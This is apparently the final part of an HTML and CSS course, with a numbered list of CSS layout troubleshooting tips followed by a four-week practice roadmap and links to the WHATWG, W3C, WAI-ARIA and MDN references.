1. **When a flex child with `text-overflow: ellipsis` or `<pre>` refuses to shrink and blows out the card** → Reach for **`min-inline-size: 0` (`min-width: 0`)** on the flex item (or **`minmax(0, 1fr)`** on the CSS Grid column) because Flex and `1fr` Grid tracks default their minimum floor to `min-content` (`auto`).
2. **When `position: sticky; top: 16px` scrolls right off the screen** → Check two culprits: replace any ancestor `overflow: hidden` with **`overflow: clip`** (which clips without creating a scroll container), and add **`align-self: start`** so a Grid/Flex sidebar isn't already stretched `100%` as tall as its track.
3. **When `z-index: 99999` still renders underneath a neighbor card with `z-index: 1`** → An ancestor has `transform`, `opacity < 1`, `filter`, or `contain`, trapping your child inside a lower **Stacking Context** — promote menus/modals to the browser **Top Layer** (`<dialog>` / `[popover]` + CSS Anchor Positioning) or remove the ancestor's lingering `transform` (`animation-fill-mode: forwards` trap!).
4. **When a decorative `::before { z-index: -1 }` vanishes behind the parent card's opaque background** → Add **`isolation: isolate`** on the heading/button so `z-index: -1` stops cleanly above the parent surface without polluting global `z-index` numbers.
5. **When a reusable card component must look stacked in a narrow sidebar and horizontal in a wide main column on the same desktop screen** → Reach for **Container Queries** (`container: slot / inline-size` on the outer wrapper + `@container slot (inline-size >= 24rem)` + `cqi` units), never viewport `@media`.
6. **When three sibling cards in a grid row have 1-line vs 3-line titles and their inner descriptions/footers look jagged** → Reach for **`grid-row: span 3; display: grid; grid-template-rows: subgrid`** on `.card` (and put any `container-type: inline-size` on `.card-body` inside, never on the `subgrid` element itself!).
7. **When a small collection of variable-width tags, buttons, or nav links needs to wrap naturally along one axis** → Reach for **Flexbox** (`display: flex; flex-wrap: wrap; gap: 0.5rem`), using `margin-inline-start: auto` to push trailing actions to the far edge.
8. **When third-party vendor CSS with IDs (`#cal td.active`) overrides your single-class utilities or components** → Declare **`@layer reset, vendor, components, utilities;`** upfront and import vendor styles into `layer(vendor)` so `(0, 1, 0)` utilities beat `(1, 3, 2)` vendor selectors with zero `!important`.
9. **When outer `.prose ul` or nested `.theme-dark` styles bleed into embedded demo slots or inner light cards** → Reach for **`@scope (.prose) to (.demo-slot)`** donut scoping (and `light-dark()` + `color-scheme` tokens).
10. **When a parent card or form row needs to change layout or border color based on whether an optional `<img>` or `:user-invalid` input exists inside it** → Reach for relational **`:has(> img)`** or **`:has(input:user-invalid)`** instead of prop-drilling modifier classes or JS event listeners.
11. **When client-side search hides table rows (`[hidden]`) and breaks `tr:nth-child(even)` zebra striping** → Reach for pre-filtered **`:nth-child(even of :not([hidden]))`**.
12. **When a child's `margin-top` leaks out through the top of a borderless parent banner and pushes the whole banner down** → Add **`display: flow-root`** on the parent banner (or use parent `padding-block` instead of outer child margins).
13. **When an `<img>` inside a bordered wrapper leaves a mysterious `4px` empty strip below the image** → Set **`img { display: block; }`** to exit Inline Formatting Context alphabetic-baseline descender reservation.
14. **When full-bleed `width: 100vw` causes an unwanted `15px` horizontal scrollbar on desktop** → Replace `100vw` negative-margin hacks with a **Named-Line Breakout Grid** (`[full-start] minmax(1rem, 1fr) [content-start] min(65ch, 100% - 2rem) [content-end] minmax(1rem, 1fr) [full-end]`).
15. **When mobile bottom action bars get clipped behind iOS Safari / Android Chrome URL toolbars under `100vh`** → Cascade **`min-block-size: 100vh; min-block-size: 100dvh;`** plus `env(safe-area-inset-bottom)` padding.
16. **When animating `<dialog>` or `[popover]` open and closed to `display: none`** → Pair **`@starting-style`** (placed *after* the `[open]` rule!) with **`transition: opacity 200ms, scale 200ms, overlay 200ms allow-discrete, display 200ms allow-discrete`**.
17. **When animating a gradient angle (`conic-gradient`) or custom variable smoothly in CSS** → Register a Houdini typed custom property via **`@property --angle { syntax: "<angle>"; inherits: false; initial-value: 0deg; }`**.
18. **When a drawer, progress bar, or card reorder drops below 60 fps on mobile** → Switch `left`/`width` animations to compositor **`transform: translateX()` / `scaleX()`**, use **`animation-timeline: scroll()`** off the main thread, batch JS DOM reads before writes, and use **FLIP** or **`document.startViewTransition()`** for layout reorders.
19. **When a 50-section page spends `400ms` in initial Layout on load** → Add **`content-visibility: auto; contain-intrinsic-size: auto 420px`** to below-the-fold sections (`:nth-child(n + 3)`), keeping `Ctrl+F` and `#hash` links intact.
20. **When building a multi-hue status badge palette that fails WCAG contrast on yellow or blue** → Replace `hsl()` with perceptual **`oklch(L C var(--hue))`** + **`color-mix(in oklch, ...)`** + **`light-dark()`**.
21. **When a custom composite widget (Tabs, Toolbar, Menu) forces keyboard users to press `Tab` 15 times** → Implement **Roving `tabindex`** (`tabindex="0"` on the 1 active item, `tabindex="-1"` on siblings, cycled via `ArrowLeft`/`ArrowRight`/`Home`/`End`).
22. **When custom focus rings (`box-shadow`) and borderless cards vanish in Windows High Contrast Mode (`forced-colors: active`)** → Replace `outline: none` with **`outline: 2px solid transparent`** and give borderless surfaces **`border: 1px solid transparent`**.

---

<a id="48-where-to-go-next"></a>

## 48. Where to Go Next

### Theory

- **Course Complete** `48 / 48 Topics Mastered` <!-- great -->
- **Practice Mode** `Build Without Frameworks First` <!-- great -->

Reading specifications builds mental models; **deliberate implementation under real constraints** turns those mental models into muscle memory.

#### Four-Week Deliberate Practice Roadmap

1. **Week 1 — Semantic HTML, Landmarks, Media & Native Forms (Topics 1–5, 17–21):** Build a zero-JavaScript multi-step checkout and documentation article page. Verify `0` heading skips, `0.00` CLS across slow-3G throttled `<picture>` AVIF loads, full keyboard `Tab` operability, `<dialog>` + `<form method="dialog">` confirmations, and `:user-invalid` constraint validation.
2. **Week 2 — Modern Cascade, Intrinsic Layout, `subgrid` & `@container` (Topics 6–14, 23–29):** Build a resizable 3-pane cloud console using `@layer reset, tokens, base, components, utilities`, named-line breakout articles, `subgrid` pricing cards, drop-anywhere `@container` telemetry widgets, and Top-Layer `[popover]` menus tethered via CSS Anchor Positioning (`flip-block`).
3. **Week 3 — Compositor Motion, SVG, Scroll Timelines & Core Web Vitals (Topics 15, 22, 30–35):** Add `pathLength="100"` animated SVG gauges, `@starting-style` discrete dialog transitions, off-main-thread `scroll()` / `view()` timelines, same-document & cross-document View Transitions, and `content-visibility: auto` — verifying **0 green flashes** in DevTools Paint Flashing and **0 purple Forced Reflow triangles** in the Performance panel.
4. **Week 4 — Perceptual Color Systems, High-Contrast Resilience & Defensive Audits (Topics 36–45):** Build a 3-tier `oklch()` + `light-dark()` + `@property` token system, stress-test every component at **`200%` root font zoom**, **`dir="rtl"` Arabic directionality**, **`forced-colors: active` Windows High Contrast**, **`@media print` A4 PDF export**, and German `+40%` string expansion.

#### Authoritative Specifications & Further Study

1. **TechToday Catalog:** Return to the [HTML & CSS Courses catalog](html-css-courses.html) or explore sibling engineering tracks on the [TechToday home hub](../../index.html).
2. **WHATWG HTML Living Standard (`https://html.spec.whatwg.org/multipage/`):** The canonical source of truth for HTML5 element content models, the tokenizer/tree-builder parser state machine, `<dialog>`, `popover`, `inert`, and form constraint validation.
3. **W3C CSS Specifications & Drafts (`https://drafts.csswg.org/`):** Primary specifications for CSS Cascade & Inheritance Level 5/6 (`@layer`, `@scope`), CSS Grid Level 2 (`subgrid`), CSS Containment Level 3 (`@container`), CSS Anchor Positioning, CSS Color Level 4/5 (`oklch`, `color-mix`), and CSS View Transitions.
4. **W3C WAI-ARIA Authoring Practices Guide — APG (`https://www.w3.org/WAI/ARIA/apg/`):** Official keyboard interaction contracts, roving `tabindex` specifications, and ARIA role/state patterns for every composite UI widget.
5. **MDN Web Docs — HTML & CSS Reference (`https://developer.mozilla.org/en-US/docs/Web`):** Cross-browser Baseline compatibility data, interactive property inspectors, and DOM/CSSOM API documentation.
